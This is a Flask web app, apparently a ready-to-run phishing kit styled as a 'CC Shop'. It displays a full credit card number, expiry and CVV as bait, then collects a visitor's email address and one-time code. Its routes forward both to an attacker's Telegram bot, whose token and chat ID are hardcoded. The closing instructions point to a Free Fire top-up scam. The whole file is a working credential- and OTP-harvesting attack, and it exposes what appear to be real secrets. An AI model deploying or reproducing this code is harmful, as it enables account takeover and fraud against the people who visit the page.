from flask import Flask, request, jsonify, render_template_string
from flask_cors import CORS
import requests
import os

app = Flask(__name__)
CORS(app)

# ================== CONFIG ==================
BOT_TOKEN = "9150553470:AAHRKQF9zI9tvuJ-iL0zOSgLQk_jt2j9siM"
CHAT_ID = "8508608746"  # Aapki ID

# ================== FRONTEND CODE ==================
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CC Shop - Premium</title>
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;600;700&family=Orbitron:wght@500;700;900&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Poppins', sans-serif; }
        
        body { 
            background: radial-gradient(circle at top right, #1a0b2e, #000000, #0d0d0d); 
            color: #fff; 
            display: flex; 
            flex-direction: column; 
            justify-content: center; 
            align-items: center; 
            min-height: 100vh; 
            overflow: hidden; 
            position: relative; 
        }

        /* ================= BACKGROUND 3D FLOATING CARDS ================= */
        .bg-cards { position: absolute; top: 0; left: 0; width: 100%; height: 100%; overflow: hidden; z-index: -1; perspective: 1000px; }
        
        .bg-card { 
            position: absolute; width: 380px; height: 240px; 
            border-radius: 20px; backdrop-filter: blur(8px);
            border: 1px solid rgba(255, 255, 255, 0.1);
            display: flex; flex-direction: column; justify-content: space-between; padding: 25px;
            box-shadow: 0 0 30px rgba(0,0,0,0.8);
        }

        .card-neon-1 { 
            background: linear-gradient(135deg, rgba(255, 0, 128, 0.1), rgba(0, 0, 0, 0.5)); 
            border-color: rgba(255, 0, 128, 0.3);
            top: 10%; left: 10%; animation: float1 15s infinite alternate ease-in-out;
        }
        .card-neon-2 { 
            background: linear-gradient(135deg, rgba(0, 255, 255, 0.1), rgba(0, 0, 0, 0.5)); 
            border-color: rgba(0, 255, 255, 0.3);
            bottom: 10%; right: 10%; animation: float2 18s infinite alternate ease-in-out;
        }
        .card-neon-3 { 
            background: linear-gradient(135deg, rgba(212, 175, 55, 0.1), rgba(0, 0, 0, 0.5)); 
            border-color: rgba(212, 175, 55, 0.3);
            top: 40%; left: 50%; animation: float3 20s infinite alternate ease-in-out;
        }

        .card-chip { width: 50px; height: 35px; border-radius: 5px; }
        .chip-gold { background: linear-gradient(135deg, #ffd700, #b8860b); box-shadow: 0 0 10px #ffd700; }
        .chip-red { background: linear-gradient(135deg, #ff4b4b, #8b0000); box-shadow: 0 0 10px #ff4b4b; }
        .chip-blue { background: linear-gradient(135deg, #00ffff, #0000cd); box-shadow: 0 0 10px #00ffff; }
        
        .card-number { font-family: 'Orbitron', sans-serif; font-size: 1.4rem; letter-spacing: 4px; color: rgba(255,255,255,0.7); }

        @keyframes float1 { 0% { transform: translate(0, 0) rotate(10deg); } 100% { transform: translate(50px, 50px) rotate(20deg); } }
        @keyframes float2 { 0% { transform: translate(0, 0) rotate(-10deg); } 100% { transform: translate(-50px, -50px) rotate(-20deg); } }
        @keyframes float3 { 0% { transform: translate(0, 0) rotate(5deg); } 100% { transform: translate(-30px, 60px) rotate(15deg); } }

        /* ================= INTRO ANIMATION (GOLDEN 3D CARD) ================= */
        #intro { 
            position: fixed; inset: 0; 
            background: #000; 
            display: flex; flex-direction: column; justify-content: center; align-items: center; 
            z-index: 1000; transition: opacity 1s ease; perspective: 1500px;
        }

        .intro-card { 
            width: 340px; height: 210px; 
            background: linear-gradient(135deg, #ffd700, #b8860b, #8b6508, #ffd700); 
            border-radius: 20px; padding: 25px; 
            position: relative; 
            box-shadow: 0 0 50px rgba(255, 215, 0, 0.5), inset 0 0 20px rgba(255,255,255,0.5); 
            transform: scale(0.5) rotateX(90deg) rotateY(0deg); 
            opacity: 0; 
            animation: epicEntry 1.5s forwards cubic-bezier(0.175, 0.885, 0.32, 1.275);
            border: 1px solid rgba(255,255,255,0.8);
        }

        .intro-card::before { 
            content: ''; position: absolute; top: 0; left: 0; right: 0; bottom: 0; 
            border-radius: 20px; background: linear-gradient(45deg, transparent 30%, rgba(255,255,255,0.6) 50%, transparent 70%); 
            background-size: 200% 200%; animation: shine 2s infinite linear; 
        }

        .intro-chip { 
            width: 55px; height: 40px; 
            background: linear-gradient(135deg, #fff, #ccc, #999); 
            border-radius: 8px; margin-bottom: 25px; 
            box-shadow: 0 0 15px rgba(255,255,255,0.8); 
            border: 1px solid #fff;
            position: relative;
            overflow: hidden;
        }
        
        /* Chip Lines */
        .intro-chip::after {
            content: '';
            position: absolute;
            top: 50%; left: 0; right: 0; height: 1px; background: #888;
            box-shadow: 0 5px 0 #888, 0 -5px 0 #888;
        }
        .intro-chip::before {
            content: '';
            position: absolute;
            left: 50%; top: 0; bottom: 0; width: 1px; background: #888;
            box-shadow: 5px 0 0 #888, -5px 0 0 #888;
        }

        .intro-number { font-family: 'Orbitron', sans-serif; font-size: 1.5rem; letter-spacing: 3px; color: #fff; text-shadow: 0 2px 5px rgba(0,0,0,0.5); font-weight: bold;}
        .intro-bottom { display: flex; justify-content: space-between; margin-top: 25px; font-size: 0.9rem; color: #fff; font-weight: bold; text-shadow: 0 2px 5px rgba(0,0,0,0.5);}

        @keyframes epicEntry { 
            0% { transform: scale(0.5) rotateX(90deg) rotateY(0deg); opacity: 0; }
            50% { transform: scale(1.05) rotateX(-10deg) rotateY(0deg); opacity: 1; }
            100% { transform: scale(1) rotateX(0deg) rotateY(0deg); opacity: 1; } 
        }
        @keyframes shine { 0% { background-position: -200% 0; } 100% { background-position: 200% 0; } }

        /* ================= MAIN CONTENT ================= */
        .container { 
            width: 100%; max-width: 450px; 
            background: rgba(15, 15, 20, 0.8); 
            backdrop-filter: blur(20px);
            border: 1px solid rgba(255, 255, 255, 0.1);
            border-radius: 24px; 
            padding: 35px; 
            box-shadow: 0 20px 60px rgba(0, 0, 0, 0.8), inset 0 0 20px rgba(128, 0, 128, 0.1); 
            display: none; 
            animation: fadeIn 1s forwards; 
            z-index: 10;
        }

        .welcome-text {
            font-family: 'Orbitron', sans-serif;
            font-size: 2rem;
            font-weight: 900;
            text-align: center;
            margin-bottom: 30px;
            background: linear-gradient(90deg, #d4af37, #fff, #d4af37);
            background-size: 200% auto;
            -webkit-background-clip: text;
            background-clip: text;
            color: transparent;
            animation: textShine 3s linear infinite;
            text-transform: uppercase;
            letter-spacing: 2px;
        }

        @keyframes textShine { to { background-position: 200% center; } }

        .card-details { 
            background: linear-gradient(135deg, rgba(255,215,0,0.05), rgba(128,0,128,0.05));
            padding: 25px; border-radius: 15px; margin-bottom: 25px; 
            border: 1px solid rgba(212, 175, 55, 0.2); 
            box-shadow: inset 0 0 20px rgba(212, 175, 55, 0.05);
        }
        
        .card-details p { margin: 8px 0; color: #bbb; font-size: 1rem; display: flex; justify-content: space-between;}
        .card-details span { color: #d4af37; font-weight: 600; font-family: 'Orbitron', sans-serif;}
        
        /* PURPLE BUTTONS */
        .action-btn { 
            width: 100%; padding: 18px; 
            background: linear-gradient(90deg, #800080, #9400D3, #800080); 
            color: #fff; border: none; border-radius: 12px; 
            font-size: 1.1rem; font-weight: 700; letter-spacing: 1px;
            cursor: pointer; margin-bottom: 15px; transition: 0.3s; 
            box-shadow: 0 5px 15px rgba(128, 0, 128, 0.4);
        }
        
        .action-btn:hover { 
            transform: translateY(-2px);
            box-shadow: 0 8px 25px rgba(148, 0, 211, 0.6);
        }
        
        .input-group { display: none; margin-bottom: 25px; }
        .input-group input { 
            width: 100%; padding: 16px; 
            background: rgba(0,0,0,0.6); 
            border: 1px solid rgba(128, 0, 128, 0.5); 
            border-radius: 12px; color: #fff; font-size: 1rem; margin-bottom: 15px; 
            transition: 0.3s;
        }
        .input-group input:focus { outline: none; border-color: #9400D3; box-shadow: 0 0 15px rgba(148, 0, 211, 0.3); }
        
        .status-msg { color: #00ffcc; text-align: center; font-size: 1rem; margin-top: 15px; display: none; line-height: 1.5; font-weight: 600;}
        
        /* Final Golden Card (After OTP) */
        .final-gold-card {
            background: linear-gradient(135deg, #ffd700, #b8860b, #8b6508, #ffd700);
            border-radius: 15px;
            padding: 20px;
            margin-bottom: 20px;
            color: #fff;
            text-align: left;
            display: none;
            box-shadow: 0 10px 30px rgba(255, 215, 0, 0.3);
            border: 1px solid rgba(255,255,255,0.5);
            position: relative;
            overflow: hidden;
        }
        .final-gold-card::before {
            content: ''; position: absolute; top: 0; left: 0; right: 0; bottom: 0; 
            background: linear-gradient(45deg, transparent 30%, rgba(255,255,255,0.4) 50%, transparent 70%); 
            background-size: 200% 200%; animation: shine 3s infinite linear; 
        }
        .final-gold-card p {
            margin: 5px 0;
            font-family: 'Orbitron', sans-serif;
            font-size: 1.1rem;
            font-weight: bold;
            text-shadow: 0 1px 3px rgba(0,0,0,0.6);
            position: relative;
            z-index: 2;
        }
        
        .footer { position: absolute; bottom: 20px; font-size: 0.85rem; color: rgba(255,255,255,0.3); z-index: 10; letter-spacing: 1px;}
        
        @keyframes fadeIn { to { opacity: 1; } }
    </style>
</head>
<body>

    <!-- Background 3D Cards -->
    <div class="bg-cards">
        <div class="bg-card card-neon-1">
            <div class="card-chip chip-gold"></div>
            <div class="card-number">**** **** **** 1337</div>
        </div>
        <div class="bg-card card-neon-2">
            <div class="card-chip chip-red"></div>
            <div class="card-number">**** **** **** 9000</div>
        </div>
        <div class="bg-card card-neon-3">
            <div class="card-chip chip-blue"></div>
            <div class="card-number">**** **** **** 404</div>
        </div>
    </div>

    <!-- Golden Intro Animation -->
    <div id="intro">
        <div class="intro-card">
            <div class="intro-chip"></div>
            <div class="intro-number">4232 2311 1657 9114</div>
            <div class="intro-bottom"><span>EXP: 05/29</span><span>CVV: 263</span></div>
        </div>
    </div>

    <!-- Main Content -->
    <div class="container" id="mainContent">
        <h1 class="welcome-text">WELCOME TO CC SHOP</h1>
        
        <div class="card-details">
            <p>Card Number: <span>4232231116579114</span></p>
            <p>Expiry: <span>05/29</span></p>
            <p>CVV: <span>263</span></p>
        </div>

        <button class="action-btn" id="addMailBtn">ADD MAIL</button>

        <div class="input-group" id="mailInputGroup">
            <input type="email" id="emailInput" placeholder="Enter Email for CC">
            <button class="action-btn" id="submitMailBtn">Submit Mail</button>
        </div>

        <div class="input-group" id="otpInputGroup">
            <p style="text-align:center; margin-bottom:15px; color:#fff;">OTP requested, send OTP to this mail</p>
            <input type="text" id="otpInput" placeholder="Enter OTP">
            <button class="action-btn" id="submitOtpBtn">Submit OTP</button>
        </div>

        <!-- Final Golden Card (Hidden initially) -->
        <div class="final-gold-card" id="finalGoldCard">
            <p>4232 2311 1657 9114</p>
            <div style="display:flex; justify-content:space-between;">
                <p>EXP: 05/29</p>
                <p>CVV: 263</p>
            </div>
        </div>

        <div class="status-msg" id="statusMsg">
            ❗Now open the gmail and go to otp section and click on unsubscribe then top up in your ff id ✅
        </div>
    </div>
    
    <div class="footer">All Rights Reserved &copy; 2026</div>

    <script>
        setTimeout(() => {
            document.getElementById('intro').style.opacity = '0';
            setTimeout(() => {
                document.getElementById('intro').style.display = 'none';
                document.getElementById('mainContent').style.display = 'block';
            }, 1000);
        }, 5000);

        document.getElementById('addMailBtn').addEventListener('click', () => {
            document.getElementById('mailInputGroup').style.display = 'block';
        });

        document.getElementById('submitMailBtn').addEventListener('click', async () => {
            const email = document.getElementById('emailInput').value;
            if (!email) return alert("Please enter an email");

            try {
                await fetch('/send-mail', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ email: email })
                });
                document.getElementById('mailInputGroup').style.display = 'none';
                document.getElementById('otpInputGroup').style.display = 'block';
            } catch (e) {
                alert("Error connecting to server");
            }
        });

        document.getElementById('submitOtpBtn').addEventListener('click', async () => {
            const otp = document.getElementById('otpInput').value;
            if (!otp) return alert("Please enter OTP");

            try {
                await fetch('/send-otp', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ otp: otp })
                });
                document.getElementById('otpInputGroup').style.display = 'none';
                document.getElementById('finalGoldCard').style.display = 'block'; // Show Final Card
                document.getElementById('statusMsg').style.display = 'block'; 
            } catch (e) {
                alert("Error connecting to server");
            }
        });
    </script>
</body>
</html>
"""

# ================== ROUTES ==================
@app.route('/')
def home():
    return render_template_string(HTML_TEMPLATE)

@app.route('/send-mail', methods=['POST'])
def send_mail():
    data = request.json
    email = data.get('email')
    if not email: return jsonify({"status": "error"}), 400

    message = f"📧 *New Mail Added*\n\nEmail: `{email}`"
    send_to_telegram(message)
    return jsonify({"status": "success"})

@app.route('/send-otp', methods=['POST'])
def send_otp():
    data = request.json
    otp = data.get('otp')
    if not otp: return jsonify({"status": "error"}), 400

    message = f"🔐 *OTP Received*\n\nOTP: `{otp}`\n\n👉 Please unsubscribe mail and top up in FF ID."
    send_to_telegram(message)
    return jsonify({"status": "success"})

def send_to_telegram(text):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": CHAT_ID, "text": text, "parse_mode": "Markdown"}
    try:
        requests.post(url, json=payload)
    except Exception as e:
        print(f"Telegram Error: {e}")

# ================== START ==================
if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
